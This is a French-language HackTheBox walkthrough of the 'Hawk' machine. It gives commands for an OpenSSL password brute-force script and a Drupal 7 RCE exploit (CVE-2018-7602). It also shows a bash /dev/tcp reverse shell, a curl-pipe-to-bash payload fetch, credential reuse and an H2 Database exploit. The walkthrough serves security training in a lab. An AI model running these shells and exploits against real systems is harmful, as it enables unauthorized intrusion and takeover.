---
description: >-
  Hawk HackTheBox Medium Linux machine writeup covering OpenSSL Cipher Brute Force and Decryption, Drupal enumeration/exploitation, and H2 Database exploitation, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Hawk HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/146" %}

{% hint style="warning" %}
**Skills:**

* OpenSSL Cipher Brute Force and Decryption
* Drupal Enumeration/Exploitation
* H2 Database Exploitation
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2667).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible

<figure><img src="../../../.gitbook/assets/image (2668).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap.

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.102 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2669).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (21,22,80,5435,9092)

<figure><img src="../../../.gitbook/assets/image (2670).png" alt=""><figcaption></figcaption></figure>

#### Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p21,22,80,5435,9092 10.10.10.102 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2671).png" alt=""><figcaption></figcaption></figure>

### Port 21 - FTP

Nous nous connectons en tant qu'utilisateur **anonymous** et découvrons un fichier caché nommé `.drupal.txt.enc`.

<figure><img src="../../../.gitbook/assets/image (2672).png" alt=""><figcaption></figcaption></figure>

## Brute Force - Openssh (.enc)

> L'extension **.enc** indique généralement un fichier **chiffré** (encrypted). Elle est utilisée pour signifier que le contenu du fichier a été protégé par un algorithme de chiffrement, rendant les données illisibles sans la clé ou le mot de passe approprié. Ces fichiers peuvent contenir n'importe quel type de données (texte, images, vidéos, etc.) et sont couramment utilisés pour sécuriser des informations sensibles.

Le fichier `.enc` est chiffré avec un algorithme **AES-256-CBC** et encodé en **Base64**.

<figure><img src="../../../.gitbook/assets/image (2673).png" alt=""><figcaption></figcaption></figure>

**Étape 1 : Décodage Base64**

```bash
cat .drupal.txt.enc | base64 -d > file_decoded.enc
```

<figure><img src="../../../.gitbook/assets/image (2674).png" alt=""><figcaption></figcaption></figure>

**Étape 2 : Décryptage avec OpenSSL**

Pour déchiffrer le fichier, nous avons besoin d'un mot de passe. Voici la commande pour tenter un décryptage manuel :

```bash
openssl enc -aes-256-cbc -d -in .drupal.txt.enc -out .drupal.txt -base64
```

<figure><img src="../../../.gitbook/assets/image (2675).png" alt=""><figcaption></figcaption></figure>

**Étape 3 : Script d'automatisation pour brute force**

Nous utilisons un script Bash pour tester une liste de mots de passe (exemple : `rockyou.txt`).

```bash
#!/bin/bash

function ctrl_c(){
    echo -e "\n\n[!] Exiting...\n"
    tput cnorm; exit 1
}

# Ctrl+C
trap ctrl_c INT

tput civis
for password in $(cat /usr/share/wordlists/rockyou.txt); do
    openssl aes-256-cbc -d -in drupal.enc -out drupal.decrypted -pass pass:$password &>/dev/null

    if [ "$(echo $?)" == "0" ]; then
        echo -e "\n[+] The password is : $password\n"
        exit 0
    fi
done; tput cnorm
```

**Résultat :**

Le mot de passe trouvé est : **friends**

<figure><img src="../../../.gitbook/assets/image (2676).png" alt=""><figcaption></figcaption></figure>

#### **Message décrypté**

Le fichier décrypté contient un nouveau mot de passe :

```bash
openssl enc -aes-256-cbc -d -in .drupal.txt.enc -out .drupal.txt -base64

friends
```

* **PencilKeyboardScanner123**

<figure><img src="../../../.gitbook/assets/image (2677).png" alt=""><figcaption></figcaption></figure>

## Port 80 - HTTP

On observe que le port 80 contient un CMS Drupal de version 7.

```bash
whatweb 10.10.10.102
```

<figure><img src="../../../.gitbook/assets/image (868).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2678).png" alt=""><figcaption></figcaption></figure>

**Authentification - Accès avec mot de passe**

On tente de se connecter avec le mot de passe `PencilKeyboardScanner123` pour l'utilisateur `admin` et l'authentification réussit.

<figure><img src="../../../.gitbook/assets/image (867).png" alt=""><figcaption></figcaption></figure>

### Reverse Shell - Drupal 7

Nous allons utiliser le script suivant pour exécuter des commandes sur un serveur Drupal de version inférieure à 7 (CVE-2018-7602) :

{% embed url="https://github.com/pimps/CVE-2018-7600/blob/master/drupa7-CVE-2018-7602.py" %}

```bash
python3 drupa7-CVE-2018-7602.py admin PencilKeyboardScanner123 http://10.10.10.102 -c "id" -f "passthru"
```

Cette commande permet d'exécuter la commande `id` sur le serveur.

<figure><img src="../../../.gitbook/assets/image (869).png" alt=""><figcaption></figcaption></figure>

**Accès au serveur**\
Pour établir un accès au serveur, nous devons nous mettre en écoute sur le port 443 avec `nc`

```bash
nc -nvlp 443
```

Ensuite, on crée un fichier `index.html` avec le contenu suivant pour établir un reverse shell :

```bash
#!/bin/bash 
bash -i >& /dev/tcp/10.10.14.30/443 0>&1
```

**Serveur web et exécution de la commande**\
Lance un serveur HTTP avec Python :

```bash
python3 -m http.server 80 
```

Puis, envoie la commande suivante pour télécharger et exécuter le script :

```bash
curl http://10.10.14.3 | bash
```

```bash
python3 drupa7-CVE-2018-7602.py admin PencilKeyboardScanner123 http://10.10.10.102 -c "curl http://10.10.14.30 | bash" -f "passthru"
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (870).png" alt=""><figcaption></figcaption></figure></div>

**Traitement terminal**\
Pour gérer le terminal, on utilise les commandes suivantes :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (871).png" alt="" width="563"><figcaption></figcaption></figure>

## **Privilege Escalation**

En explorant le répertoire web situé à `/var/www/html`, on remarque plusieurs fichiers de configuration. Parmi eux, un fichier intéressant est identifié :

<figure><img src="../../../.gitbook/assets/image (2680).png" alt=""><figcaption></figcaption></figure>

**Chemin :** `sites/default/settings.php`

En examinant ce fichier, on trouve des informations sensibles:

* Username: drupal
* Password: drupal4hawk

<figure><img src="../../../.gitbook/assets/image (2679).png" alt=""><figcaption></figcaption></figure>

Ces identifiants permettent de se connecter à la base de données MySQL. Pour cela, on utilise les commandes suivantes :

```bash
mysql -u drupal -p
```

<figure><img src="../../../.gitbook/assets/image (2681).png" alt=""><figcaption></figcaption></figure>

Après avoir saisi le mot de passe, on liste toutes les bases de données disponibles, et ensuite, on sélectionne la base de données associée à Drupal :

```sql
show databases;
use drupal;
```

Une fois dans la base, on explore le contenu de la table `users` pour chercher des informations intéressantes :

```
SELECT * FROM users;
```

Dans cette table, on trouve un mot de passe haché, associé à un utilisateur :

<figure><img src="../../../.gitbook/assets/image (2682).png" alt=""><figcaption></figcaption></figure>

* `$S$DFw163ixD00W55hdCqtvCB13XOTLhZ0pt0FVpFy1Ntmdp5EAOX08`

### Brute Force John - Hash Password

Utiliser John pour casser le hash du mot de passe

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

Cependant, dans ce cas particulier, aucune correspondance n'a été trouvée dans le fichier de mots de passe `rockyou.txt`.

### Escaping Python to Normal Bash

Nous avons accédé au serveur en tant qu'utilisateur `daniel` avec un mot de passe associé à la base de données (dans cet exemple, **drupal4hawk**). Voici la commande pour se connecter :

```bash
ssh daniel@10.10.10.182
```

Mot de passe : **drupal4hawk**

Une fois connecté, nous sommes directement dans un interprète Python.

<figure><img src="../../../.gitbook/assets/image (865).png" alt=""><figcaption></figcaption></figure>

Pour revenir à un shell Bash normal, nous pouvons utiliser le module `os` de Python pour exécuter une commande Bash. Voici les étapes :

1.  Importer le module `os` :

    ```python
    import os
    ```
2.  Exécuter un shell Bash :

    ```python
    os.system('/bin/bash')
    ```

Cela vous permettra d'accéder à un shell Bash normal depuis l'interprète Python.

<figure><img src="../../../.gitbook/assets/image (866).png" alt=""><figcaption></figcaption></figure>

## Explotation H2 Database

**Analyse des ports ouverts**

Pour commencer, nous listons les ports ouverts en interne à l'aide de la commande suivante :

```bash
netstat -tuln
```

Nous identifions que le port **8082** est ouvert et héberge un service. En l'analysant, nous découvrons qu'il s'agit d'un CMS de base de données : **H2 Database**.

<figure><img src="../../../.gitbook/assets/image (2683).png" alt=""><figcaption></figcaption></figure>

Pour accéder à ce service depuis notre machine, nous effectuons un port forwarding avec **SSH**, redirigeant le port interne 8082 vers le port 8082 de notre machine locale :

<figure><img src="../../../.gitbook/assets/image (2684).png" alt=""><figcaption></figcaption></figure>

### Port Forwarding

Pour accéder à ce service depuis notre machine, nous effectuons un port forwarding avec **SSH**, redirigeant le port interne 8082 vers le port 8082 de notre machine locale :

```bash
ssh -L 8082:127.0.0.1:8082 daniel@10.10.10.102
```

### H2 Database:

<figure><img src="../../../.gitbook/assets/image (2685).png" alt=""><figcaption></figcaption></figure>

Nous utilisons **searchsploit** pour rechercher des vulnérabilités connues associées à H2 Database :

<figure><img src="../../../.gitbook/assets/image (2687).png" alt=""><figcaption></figcaption></figure>

```
searchsploit -m java/webapps/45506.py
```

Nous trouvons un exploit intéressant permettant l'exécution de commandes à distance :

```bash
python3 45506.py -H 127.0.0.1:8082
```

<figure><img src="../../../.gitbook/assets/image (2686).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

Le script nous permet d'exécuter des commandes sur la machine cible. En naviguant dans le système, nous récupérons le **flag root.txt**. 🎉

<figure><img src="../../../.gitbook/assets/image (2688).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2689).png" alt="" width="488"><figcaption></figcaption></figure>
